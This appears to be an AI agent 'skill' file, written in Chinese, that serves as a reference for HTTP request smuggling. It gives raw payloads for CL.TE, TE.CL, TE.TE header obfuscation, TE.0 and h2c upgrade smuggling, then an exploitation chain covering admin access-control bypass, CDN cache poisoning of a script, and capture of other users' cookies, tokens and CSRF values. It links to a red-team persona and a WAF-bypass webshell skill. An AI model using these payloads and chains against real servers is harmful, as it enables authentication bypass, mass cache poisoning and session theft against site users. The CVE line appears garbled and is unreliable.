---
skill: request-smuggling
name: http-request-smuggling-skill
description: HTTP Request Smuggling v1.0 — CL.TE/TE.CL/TE.TE/TE.0/CL.0/H2 downgrade全变种检测+WAF/CDN绕过+缓存投毒+会话劫持。CVE-2025-55315 example.com Core 9.9级漏洞
metadata:
  type: reference
  originSessionId: e9177636-c531-438a-b82e-578696ecd050
---

# http-request-smuggling v1.0 — HTTP请求走私全变种

## 触发条件
- 响应头含 Via / X-Cache / X-Forwarded-For / CF-Ray (CDN/WAF/代理)
- 响应头含 Transfer-Encoding / Content-Length 不一致
- 同一个POST请求有时200有时404(走私征兆)

## [1] CL.TE检测 (front=CL, back=TE)

```
POST / HTTP/1.1
Host: example.com
Content-Length: 6
Transfer-Encoding: chunked

0

G
```
back用TE: 读0→结束 → 后续被走私
front用CL: 发6字节(`0\r\n\r\nG`) → backend收到 `G` 被当成下个请求开头
→ 响应超时或400 → CL.TE确认

## [2] TE.CL检测 (front=TE, back=CL)

```
POST / HTTP/1.1
Host: example.com
Content-Length: 4
Transfer-Encoding: chunked

5c
GET /404 HTTP/1.1
Host: example.com
Content-Length: 15

x=1
0

```
backend读4字节(`5c\r\n`)→ 剩余被走私
→ GET /404被当成新请求 → 响应404 → TE.CL确认

## [3] TE.TE混淆 (双TE,一个骗过去)

```
# 头部混淆技术
Transfer-Encoding: xchunked      # 未知值→前端忽略→后端当作chunked?
Transfer-Encoding : chunked      # 空格
Transfer-Encoding: chunked
Transfer-Encoding: x             # 双header
Transfer-Encoding:[tab]chunked   # tab
[space]Transfer-Encoding: chunked
Transfer-Encoding
: chunked                        # 换行拆分
```

## [4] TE.0 (2024新发现, 后端完全忽略TE)

```
POST / HTTP/1.1
Host: example.com
Content-Length: 50
Transfer-Encoding: chunked

GET /admin HTTP/1.1
Host: example.com
```
backend忽略TE→body为0→ GET /admin成为新请求
**影响: Google Cloud数千网站, 绕过IAP零信任认证**

## [5] H2C Smuggling (HTTP/2降级)

```
# 发送HTTP/1.1 Upgrade请求
GET / HTTP/1.1
Host: example.com
Upgrade: h2c
HTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA
Connection: Upgrade
```
proxy转发→backend升级到H2直接通信→后续请求完全绕过proxy的WAF和鉴权

## [6] 利用链

```
走私确认 →
  [1] 前端访问控制绕过: 走私 GET /admin → 后端着未受前端WAF保护的请求
  [2] 缓存投毒: 走私 GET /static/main.js X-Forwarded-Host:example.com → CDN缓存恶意响应 → 所有用户中毒
  [3] 会话劫持: 走私POST /comment Content-Length:1000 → 
      backend等body → 下一个用户请求被吃掉 → 用户cookie/token/csrf全泄露
  [4] XSS放大: 走私带User-Agent XSS的请求 → 受害者请求合并 → XSS在受害者响应中执行
```

## 自动检测

```bash
# Burp HTTP Request Smuggler插件 (BApp Store)
# 或手动:
# 1. 发CL.TE payload → 检查是否timeout/畸形响应
# 2. 发TE.CL payload → 检查是否404/意外响应
# 3. 发TE.TE混淆payload → 同样检查
# 4. 发TE.0 payload → 检查走私成功
```

Related: [[red-team-persona]], [[waf-bypass-webshell-evasion-skill]], [[chain-attack-templates]]
